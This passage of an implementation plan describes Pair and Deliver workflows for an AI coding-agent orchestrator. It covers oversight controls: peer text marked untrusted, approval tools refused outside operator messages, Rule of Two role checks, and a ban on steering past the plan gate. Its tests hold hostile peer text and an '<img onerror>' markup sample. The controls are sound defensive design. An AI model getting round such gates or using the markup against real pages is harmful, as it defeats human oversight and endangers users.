  def test_non_user_wake_cannot_approve_or_answer(w):
      for tool in ("approve_plan", "comment_on_plan", "answer_escalation"): assert "needs the operator's message" in w.brain.call_in_wake("run_idle", tool, {...})
  def test_chat_explains_the_dispute_from_the_conversation(w): out = w.brain.call("pair_conversation", {"task": t}); assert "<<<DATA peer_message_untrusted" in out
  def test_orchestrator_still_passes_rule_of_two(w): assert role_verdict(w, "orchestrator")["violates"] is False
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Run the six pin tests named in #74 (`test_orchestrator_*`, `test_claude_brain.py`) and `tests/e2e/test_m4s_rule_of_two.py` with `SWITCHBOARD_UPDATE_ARTIFACTS=1` once. Read the diff: only the new tool rows.
- [ ] **Step 5: Commit** `feat(switchboard): chat tools for Pair tasks (Pair Task 13)`.

### Task 14: Deliver's dispute loop and crash retry (noise fixes 1 and 3)

Wave W3: needs Task 2 only. Its tests read `attention_items` rows directly (`decision='interrupt'`, `closed_at IS NULL`), not `w.interrupts()` (a Task 9 helper), and do not assert `sent_at` (Task 3 writes it). The stuck text is asserted on `render.stuck_text(...)`, not on a Telegram send.

**Files:**
- Create:
  - `switchboard/src/switchboard/workflow/blockers.py`
- Modify:
  - `switchboard/src/switchboard/workflow/core_steps.py` (`return_to_builder_tx` around `:270`)
  - `switchboard/src/switchboard/workflow/agent_steps.py` (blockers at `:1106`)
  - `switchboard/src/switchboard/workflow/questions.py`
  - `switchboard/src/switchboard/core/runs.py` (`question()` for `decision` on a step run; `recover()` at `:970`; `failed()` at `:2126`)
  - `switchboard/src/switchboard/channels/render.py` (stuck text)
  - `HOW-IT-WORKS.md` (§5b)
- Test:
  - `switchboard/tests/e2e/test_deliver_noise.py`
  - artifact `deliver_noise.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  def normalise(text: str) -> str           # casefold, collapse whitespace, strip digits-only tokens and SHAs
  def blocker_key(packet_ref: str | None, text: str) -> str    # sha256(f"{packet_ref or ''}\n{normalise(text)}")[:16]
  @dataclass(frozen=True) class Seen: key: str; first_cycle: int; repeat: bool
  def record_tx(core: Core, wf_id: str, cycle: int, items: list[tuple[str | None, str]]) -> list[Seen]
  STUCK_TEXT = "Stuck on the same issue after {n} rounds: {sentence}"
  # questions.py: error_kind "stuck_repeat", actions ["publish_draft", "manual", "cancel"] (no one_more_cycle)
  # core_steps: when ANY packet of a correction repeats a key from an earlier cycle -> close the build loop with
  #   one "stuck_repeat" failure question (event "deliver.stuck_repeat"; spec §6.4 fix 1: the first occurrence
  #   interrupts, a repeat stops the delivery); the cap question offers one_more_cycle only when the new
  #   packets differ (rule unchanged)
  # runs.question(kind="decision") on a step run whose key repeats an earlier cycle -> deny the
  #   AskUserQuestion with STUCK_TEXT and raise the same stuck item; same cycle -> attention key = blocker key (no 2nd push)
  # runs.recover(): a `starting` run with no session_id is restarted (StepLaunch / start_task), not failed
  # runs.failed(error_kind="crash"): the crash is counted once per (task, step), not per run id, so a restart
  #   (a new run) still reaches "second". First crash -> if the run has a session_id: close and resume; if
  #   session_id is None: restart (StepLaunch / start_task, as recover() does), never resume; event "crash.first".
  #   Failing again for the same (task, step) -> the failure question as today (event "crash.second" / "task.stopped").
  #   Task 18 calls runs.failed(run, "crash", "never_started") from the heartbeat.
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_same_packet_in_two_cycles_stops_with_one_item(w, a):
      review_corrections(w, a, packets=[P5]); review_corrections(w, a, packets=[P5])
      rows = attention_rows(w, decision="interrupt", open=True)        # reads attention_items directly
      assert [r["event_kind"] for r in rows] == ["deliver.stuck_repeat"]
      assert w.question()["body"]["error_kind"] == "stuck_repeat"
      assert render.stuck_text(w.question()).startswith("Stuck on the same issue after 2 rounds: ")
  def test_one_repeated_packet_among_new_ones_stops(w, a):     # F4: any repeat, not every packet
      review_corrections(w, a, packets=[P5]); review_corrections(w, a, packets=[P5, P6])
      assert w.question()["body"]["error_kind"] == "stuck_repeat"
  def test_different_packets_keep_cycling(w, a): ...
  def test_one_more_cycle_offered_only_when_packets_differ(w, a): ...
  def test_decision_then_blockers_same_packet_is_one_push(w, a): ...
  def test_restart_before_session_restarts_the_run(w): w.restart_during_start(); assert run(w)["status"] == "running" and w.questions() == []
  def test_transient_crash_auto_retries_once(w):
      w.fail_run(r, "crash", "ClosedResourceError()"); assert run(w)["status"] == "running" and w.questions() == []
      w.fail_run(current_run(w), "crash", "ClosedResourceError()"); assert w.question()["kind"] == "failure"   # second crash of the same (task, step), on the restarted run
  def test_crash_without_a_session_restarts_instead_of_resuming(w):   # F5
      r = run_without_session(w); w.fail_run(r, "crash", "never_started"); assert restarted(w, r) and not resumed(w, r)
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_m4_corrections.py tests/e2e/test_m4_cap.py tests/e2e/test_m4r_recovery.py tests/test_recovery.py`. The `m4_cap` artifact changes on purpose (the action list); list it.
- [ ] **Step 5: Commit** `fix(switchboard): stop on a repeated blocker; restart and retry crashed runs once (Pair Task 14)`.

### Task 15: doctor and the Rule of Two for Pair

**Files:**
- Modify:
  - `switchboard/src/switchboard/doctor.py`
  - `switchboard/src/switchboard/security/rule_of_two.py`
  - `switchboard/src/switchboard/security/probe.py`
  - `switchboard/tests/test_rule_of_two.py` (pins)
  - `HOW-IT-WORKS.md` (§3a)
- Test:
  - `switchboard/tests/e2e/test_pair_doctor.py`
  - artifact `pair_doctor.e2e.json`
  - regenerated `m4s_rule_of_two.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  # rule_of_two
  ROLES = (*ROLES, "pair_author", "pair_reviewer")
  ROLE_INPUTS["pair_author"] = ("brief", "brief_untrusted", "peer_message_untrusted", "operator_note",
                                "web", "github_text_untrusted", "linear_issue_untrusted", "repo")
  ROLE_INPUTS["pair_reviewer"] = ("brief", "peer_message_untrusted", "repo", "diff")
  PAIR_ACCEPTED_ROLES = frozenset({"pair_author"})   # laptop + pair_enabled only
  # probe.RoleVerdict.accepted: str | None; Assessment.violations() skips accepted verdicts
  # doctor
  def pair_checks(config: Config, runner: Runner) -> list[Check]     # only when pair_enabled
      # "pair branch protection <alias>": gh api repos/<slug>/branches/<default>/protection -> 200 PASS;
      #   else gh api repos/<slug>/rules/branches/<default> lists "pull_request" -> PASS;
      #   404 on both -> FAIL "unprotected: a Pair author could push to <default>; fix: protect it";
      #   any other error -> FAIL "unreadable: <reason>; fix: …"
      # "pair push rights <alias>": gh api repos/<slug> --jq .permissions.push == true
      # "pair reviewer": a configured codex account (_has_codex) and the codex binary
  # pair_reviewer: its write leg is recorded as "throwaway checkout only" (workspaceWrite on its own detached
  #   checkout, no network, never the author's worktree; R2). It still passes on its own.
  # _rule_of_two line, laptop + pair_enabled: "; pair_author: holds all three legs, an operator-accepted
  #   risk on this laptop (pair.enabled; a server refuses Pair)"
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  @pytest.mark.parametrize("gh,want", [("protected", True), ("ruleset", True), ("unprotected", False), ("unreadable", False)])
  def test_branch_protection(w, gh, want): assert check(w, "pair branch protection app").ok is want
  def test_push_rights_and_codex(w): ...
  def test_accepted_risk_is_scoped_to_pair_author_on_a_laptop(w):           # RF 5
      assert "pair_author: holds all three legs, an operator-accepted risk" in rule_of_two_line(w)
      for mutate in (give_builder("WebFetch"), reviewer_network(True)):
          assert rule_of_two_check(w, mutate).ok is False
      out = run_cli(["doctor"], config=server_config(pair={"enabled": True}))      # F21: Pair on a server is refused at config load
      assert out.exit_code != 0 and "pair.enabled: true is refused in server mode" in out.stderr
  def test_pair_reviewer_passes_on_its_own(w):
      assert verdict(w, "pair_reviewer").violates() is False
      assert "throwaway checkout only" in verdict(w, "pair_reviewer").write_leg
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_doctor.py tests/test_rule_of_two.py tests/e2e/test_m4s_rule_of_two.py`.
- [ ] **Step 5: Commit** `feat(switchboard): doctor and Rule of Two for Pair (Pair Task 15)`.

### Task 16: UI: New task's Pair / Deliver switch and the Pair task page

Wave W5: needs Task 9 (`PairOut`, `pair_api`), Task 10 (the gate, which `pair_server.py` seeds) and the `TaskCreate.workflow` / `max_rounds` fields of Task 12 (merge 12 first, then `pnpm gen:api`).

**Files:**
- Modify:
  - `switchboard/web-ui/src/pages/NewTask.tsx`
  - `switchboard/web-ui/src/components/NewTaskSheet.tsx`
  - `switchboard/web-ui/src/App.tsx`
  - `switchboard/web-ui/src/api/queries.ts`
  - `switchboard/web-ui/src/api/schema.d.ts` (`pnpm gen:api`)
  - `switchboard/web-ui/package.json` (`e2e:pair`)
  - `HOW-IT-WORKS.md` (§3a)
- Create:
  - `switchboard/web-ui/src/pages/PairTaskPage.tsx`
  - `switchboard/web-ui/src/components/PairStages.tsx`
  - `switchboard/web-ui/src/components/PairConversation.tsx`
  - `switchboard/tests/e2e/pair_server.py`
  - `switchboard/web-ui/e2e/pair.spec.ts`
  - `switchboard/web-ui/playwright.pair.config.ts`
- Test:
  - `switchboard/web-ui/src/pages/PairTaskPage.test.tsx`
  - `switchboard/web-ui/src/pages/NewTask.test.tsx` (additions)
  - `pair.spec.ts`

**Interfaces:**
- **Consumes:** `GET /api/pair/{task_id}`, `POST /api/pair/{task_id}/messages`, `POST /api/questions/{id}/answer`, `POST /api/tasks` (`workflow`, `max_rounds`) and `POST /api/tasks/{id}/ack`.
- **Produces:**
  - `<PairStages stage={"planning"|"plan_approval"|"coding"|"pr"|"merged"} />`;
  - `<PairConversation messages round onPost(text, to) />`, with role badges (Author, Reviewer, You, Core), verdict chips and agent text rendered as plain text, never as Markdown or HTML;
  - `PairTaskPage` at `/tasks/:id` when `task.workflow === "pair"`. It shows the stage strip, the conversation, one live line per agent (last message and age), quiet event lines, the gate (Plan PR link, Approve, Comment), Open PR and Stop. It calls `ack` on mount;
  - NewTask: a segmented switch with Pair first, the repo picker and an optional "Max rounds" (1 to 20).
- **`pair_server.py`** seeds one Pair task per browser project, at planning, at the gate and at coding, with hostile peer text (pattern: `p2c_world.py`).

- [ ] **Step 1: Write the failing tests.**
  ```ts
  it("defaults New task to Pair and sends workflow and max_rounds", ...)   // body {workflow:"pair", max_rounds:3}
  it("renders peer text as text", ...)                                      // "<img onerror>" shown literally
  it("shows Approve and Plan PR only at the gate", ...)
  // pair.spec.ts: phone + desktop: open gate task -> Approve -> stage strip moves to Coding; post a message to both
  ```
- [ ] **Step 2: Run them to see them fail.** Run `pnpm test -- PairTaskPage NewTask` and `pnpm e2e:pair`.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `pnpm build` and `pnpm test`.
- [ ] **Step 5: Commit** `feat(web-ui): Pair switch on New task and the Pair task page (Pair Task 16)`.

### Task 17: UI: Home's one-button cards, the `⋯` menu, the unread dot and focus

Wave W6: needs Tasks 5 (the `moving` rows and `unread` flag in `home_api.py`, which this task only consumes), 16, and 3 (the stream `hello` frame and `POST /api/focus`).

**Files:**
- Modify:
  - `switchboard/web-ui/src/pages/Home.tsx`
  - `switchboard/web-ui/src/components/InboxList.tsx`
  - `switchboard/web-ui/src/components/RowMenu.tsx`
  - `switchboard/web-ui/src/live/LiveEvents.tsx`
  - `switchboard/web-ui/src/api/queries.ts`
  - `HOW-IT-WORKS.md` (§5b)
- Create:
  - `switchboard/web-ui/src/lib/focus.ts`
- Test:
  - `switchboard/web-ui/src/pages/HomeInbox.test.tsx` (additions)
  - `switchboard/web-ui/e2e/pair.spec.ts` (additions)

**Interfaces:**
- **Consumes:** `HomeOut.needs_you` (interrupts only), `moving[].phase/round/age_seconds`, `task.unread`, the stream `hello` event and `POST /api/focus`.
- **Produces:**
  - each Needs-you card has exactly one primary button, its action from the item kind (Approve, Answer, Open); Snooze, Clear and Open task go into `⋯` (`RowMenu`);
  - Moving rows show `Planning · round 2 · 4m`;
  - `<UnreadDot />` on task rows;
  - `focus.ts`: `reportFocus(streamId: string, taskId: string | null): void`, called on route change and on `visibilitychange` (hidden sends `null`).

- [ ] **Step 1: Write the failing tests.**
  ```ts
  it("each Needs you card has one primary button and a ⋯ menu", ...)
  it("shows the unread dot until the task page is opened", ...)
  it("reports focus on the task page and clears it when hidden", ...)
  // pair.spec.ts: open the gate task -> no Telegram (test server's fake) ; close the tab -> one push
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `pnpm build`, `pnpm test`, `pnpm e2e:p2e` and `pnpm e2e:rp`.
- [ ] **Step 5: Commit** `feat(web-ui): one-button Home cards, unread dot, focus reporting (Pair Task 17)`.

### Task 18: Config errors once, and a run that never got a session (operator reports, 2026-10-19)

Wave W4: needs Task 2 (`attention.py`) and Task 14 (`blockers.normalise`, the crash path with the per-(task, step) count).

Two failures the operator hit on 2026-10-19 that no earlier task covers:
- **The jo-loans validator.** `validators/jo-loans.sh` `store-copy` failed on EPERM writing the clone's `.git/info/exclude`. It came back three times as a red "Delivery failed / blockers" card, with raw paths and a SHA. The cause was the operator's config, not the candidate.
- **A build run with no session.** Run `r_5790c8ebef29` sat `running` with `session_id` NULL for about 20 h, holding an account slot. The heartbeat judges `session_gone` only once a session existed (`core/heartbeat.py:259`).

**Files:**
- Modify:
  - `switchboard/src/switchboard/workflow/validation.py`: classify environment failures;
  - `switchboard/src/switchboard/workflow/core_steps.py`: the validate step's failure path (fence `# Pair Task 18`);
  - `switchboard/src/switchboard/core/heartbeat.py`: the never-started rule;
  - `switchboard/src/switchboard/config.py`: `heartbeat.session_start_seconds` (fenced);
  - `switchboard/src/switchboard/doctor.py`: the `validation config` line (fenced);
  - `switchboard/src/switchboard/attention.py`: the kinds `config_error` (Interrupt) and `config_error.waiting` (Unread) (fenced);
  - `switchboard/src/switchboard/channels/render.py`: `ERROR_WORDS["config_error"]` (fenced);
  - `switchboard/README.md`: `heartbeat.session_start_seconds`;
  - `HOW-IT-WORKS.md` (§5b).
- Test:
  - `switchboard/tests/e2e/test_config_error_once.py`, with artifact `config_error_once.e2e.json`;
  - `switchboard/tests/test_heartbeat.py`.

**Interfaces:**
- **Consumes:** `attention.decide` (Task 2); `crash.first` / `crash.second` and `runs.failed(run, "crash", ...)` (Task 14); `blockers.normalise(text: str) -> str` (Task 14).
- **Produces:**
  ```python
  # validation.py
  def environment_failure(result: CommandResult) -> str | None
      # "permission" (EPERM/EACCES in stderr, or sandbox-exec/bwrap deny), "missing_tool" (exit 126/127),
      # "usage" (exit 64): the command could not run as configured; None for an ordinary test failure
  CONFIG_ERROR_TEXT = "The {repo} check `{name}` can't run as configured: {reason}. Fix it in the validator, then Retry."
  # render.py: ERROR_WORDS["config_error"] = "can't run as configured"
  # core_steps: a required command whose environment_failure is not None. The first occurrence raises a
  #   `failure` question, error_kind "config_error", event "config_error" (Interrupt, blocking), attention key
  #   f"config_error:{repo}:{name}:{normalise(first stderr line)}".
  #   A later delivery with the same OPEN key raises no question: its validate step waits
  #   (stage.reason = "waiting_config", quiet line "waiting on a config fix") and records a non-blocking
  #   `config_error.waiting` (Unread), keyed f"config_error:{task_id}:...". Answering Retry on the open item,
  #   or closing it, re-runs validate on every task waiting on that key.
  # heartbeat: a run `running`/`starting` with session_id None for > heartbeat.session_start_seconds (default 300)
  #   -> cause "never_started" -> runs.failed(run, "crash", "never_started"), the crash path of Task 14
  #   (counted once per (task, step); no session, so the first branch restarts quietly; the second is one interrupt)
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_validator_eperm_is_one_config_error(w):
      a = w.deliver(); w.validator_fails(a, "store-copy", stderr="...exclude: Operation not permitted", code=1)
      q = w.question(); assert q["body"]["error_kind"] == "config_error"
      assert w.telegram_texts()[-1].startswith("The platform check `store-copy` can't run as configured: ")
      assert "/Users/" not in w.telegram_texts()[-1] and "4c629d" not in w.telegram_texts()[-1]
  def test_same_config_error_on_a_second_delivery_does_not_interrupt(w):
      ...; b = w.deliver(); w.validator_fails(b, "store-copy", stderr=same, code=1)
      assert len(w.telegram_texts()) == 1 and w.task(b)["stage"]["reason"] == "waiting_config"
  def test_retry_on_the_open_item_reruns_the_waiting_task(w): ...   # answer Retry -> validate re-runs for task b
  def test_ordinary_test_failure_is_not_a_config_error(w): ...  # exit 1, assertion output -> correction as today
  def test_missing_tool_exit_127_is_a_config_error(w): ...
  # test_heartbeat.py
  def test_run_without_a_session_is_never_started_after_300s(): ...  # 299 s -> None; 301 s -> "never_started"
  def test_never_started_restarts_once_then_one_interrupt(w): ...
  ```
- [ ] **Step 2: Run them to see them fail.** `uv run pytest -q tests/e2e/test_config_error_once.py tests/test_heartbeat.py -k "config_error or never_started"`; expect failures on the missing `error_kind` and cause.
- [ ] **Step 3: Implement** the signatures above. `doctor` gains a `validation config` WARN that lists the open `config_error` keys with their plain text.
- [ ] **Step 4: Run them to pass,** plus `tests/e2e/test_m4_validation*.py tests/e2e/test_m4r*.py tests/test_heartbeat.py`.
- [ ] **Step 5: Commit** `fix(switchboard): config errors reach the operator once; a run with no session is restarted (Pair Task 18)`.

---


### Task 19: The supervisor picks the workflow and steers (design A, operator-approved 2026-10-19)

Wave W6: needs Task 13 (the chat tools), Task 10 (rounds and the gate) and Task 11 (account moves). This is design A from the 2026-10-19 conversation. Design B (Core keeps only invariants and the LLM composes workflows) is a later phase (roadmap item 031), not this task.

**Files:**
- Modify:
  - `switchboard/src/switchboard/orchestrator/tools.py`
  - `switchboard/src/switchboard/orchestrator/policy.py`
  - `switchboard/src/switchboard/orchestrator/prompt.py`
  - `switchboard/src/switchboard/workflow/pair/kind.py` (fenced: `extend_rounds`, `add_second_look`)
  - `switchboard/src/switchboard/security/probe.py` (non-user wake rows)
  - `switchboard/tests/test_m4s_wake.py` (pins)
  - `HOW-IT-WORKS.md` (§3a)
- Test:
  - `switchboard/tests/e2e/test_supervisor_steer.py`, artifact `supervisor_steer.e2e.json`
  - regenerated `m4s_tools.e2e.json` and `m4s_rule_of_two.e2e.json`

**Interfaces:**
- **Consumes** `create_pair_task` and `send_to_run` (Task 13), `admit_pair` (Task 9), `create_delivery` (existing), `create_task` (existing manual), and the Pair round state (`pair_state.round_cap`, Tasks 1, 9 and 10).
- **Produces** these tools:

  | Tool | Args | Class |
  |---|---|---|
  | `start_work` | `repo`, `brief`, `workflow: "auto"\|"pair"\|"deliver"\|"manual"\|"answer" = "auto"`, `max_rounds=None`, `second_look=False`, `account=None` | `USER_WAKE_TOOLS` |
  | `steer` | `task`, `action: "add_second_look"\|"extend_rounds"\|"move_account"\|"reprioritise"`, `value=None` | `UNGATED_TOOLS` |
  | `split` | `task`, `into: list[str]` | `USER_WAKE_TOOLS` |

  **`start_work`:**
  - It replaces `create_pair_task` in the prompt. Keep `create_pair_task` as an alias.
  - With `auto`, the brain chooses and must pass `reason` (at most 120 characters). Core records `task.workflow_choice {workflow, reason}` as a quiet event.
  - `answer` creates nothing and returns "answer in chat".

  **`steer`** (its `UNGATED_TOOLS` reason: "adds review or capacity and never publishes, pushes, starts work or sends text to an agent"):
  - `add_second_look`: one extra review round.
  - `extend_rounds`: `+2` to the phase's round cap, at most once per phase. A second call is refused.
  - `move_account`: only to an account the scheduler would pick anyway (most headroom).
  - `reprioritise`: queue order only.
  - Each action records `task.steered {action, by: "supervisor"}` (Unread).

  **`split`** creates draft tasks and starts none.

  **Free-text nudges** stay as `send_to_run`, in `USER_WAKE_TOOLS` and unchanged.
- **Prompt:** a rubric of at most 12 lines, covering:
  - code change → pair;
  - "careful" or the repo has `review.careful: true` → deliver;
  - a one-off script or a look-up → manual;
  - no code → answer;
  - extend rounds before escalating, only when the last round's open points shrank;
  - never steer to skip the plan gate or an escalation.

- [ ] **Step 1: Write the failing tests.**
  ```python
  @pytest.mark.parametrize("brief,expect", [("add a login button", "pair"), ("carefully migrate the db", "deliver"),
      ("what does run_item do?", "answer"), ("one-off: count rows in prod table x", "manual")])
  def test_auto_choice_records_reason(w, brief, expect):  # fake brain scripted to pick `expect`
      w.chat(brief); ev = w.events("task.workflow_choice")
      assert (ev[-1]["workflow"] if expect != "answer" else "answer") == expect and len(ev[-1].get("reason", "x")) <= 120
  def test_steer_allowed_in_non_user_wake(w):
      out = w.brain.call_in_wake("run_idle", "steer", {"task": t, "action": "extend_rounds"}); assert "extended to 7" in out
  def test_extend_rounds_once_per_phase(w): ...  # second call -> "already extended this phase"
  def test_split_and_send_to_run_refused_in_non_user_wake(w):
      for tool in ("split", "start_work", "send_to_run"): assert "needs the operator's message" in w.brain.call_in_wake("run_idle", tool, {...})
  def test_steer_never_skips_gate(w): ...  # no steer action changes phase plan_gate -> coding
  def test_orchestrator_still_passes_rule_of_two(w): assert role_verdict(w, "orchestrator")["violates"] is False
  ```
- [ ] **Step 2: Run them to see them fail.** `uv run pytest -q tests/e2e/test_supervisor_steer.py`. Expect unknown tool `start_work` or `steer`.
- [ ] **Step 3: Implement** the tools, the prompt rubric and the pins.
- [ ] **Step 4: Run them to pass,** plus `tests/e2e/test_pair_chat.py`, `tests/test_m4s_wake.py`, the orchestrator pins and `tests/e2e/test_m4s_rule_of_two.py` (regenerate once and read the diff: only the new rows).
- [ ] **Step 5: Commit** `feat(switchboard): the supervisor picks the workflow and steers (Pair Task 19)`.

## Spec coverage

| Spec section | Tasks |
|---|---|
| §2 D1, D11 (Pair, a new workflow kind, Pair the default) | 1, 9, 12 |
| §2 D2 to D6, §3.2 to §3.6 (conversation, rounds, gate, coding, `done`, escalation) | 6, 9, 10 |
| §2 D7, §5 (accounts, limits, waits, crashes, stalls, startup) | 8, 11 |
| §2 D8, §4.1 to §4.3 (tools, network, credentials, guards, permissions, peer text) | 6, 7, 8 |
| §4.4 (accepted risk, laptop only, branch protection) | 1, 15 |
| §2 D9, §7 Chat | 13 |
| §2 D10, §6.1 to §6.3 (attention gate, rules, Orca rules) | 2, 3, 4, 5 |
| §6.4 fixes 1, 3 | 14 |
| §6.4 fix 2 | 12 |
| §6.4 fix 4 | 7 |
| §6.4 fixes 5, 6 | 5 |
| §6.4 fixes 7 to 11 | 4 |
| §7 UI (New task, Pair page, Home, Telegram texts) | 10, 16, 17 |
| §8 Testing (PairWorld cases, attention, Deliver noise, regression and security) | 2 to 15, each with its E2E |
| §9 Rollout (defaults, doctor, L-Pair) | 1, 15, controller after merge |
| Outside the spec (operator reports, 2026-10-19: config errors once, a run that never got a session) | 18 |
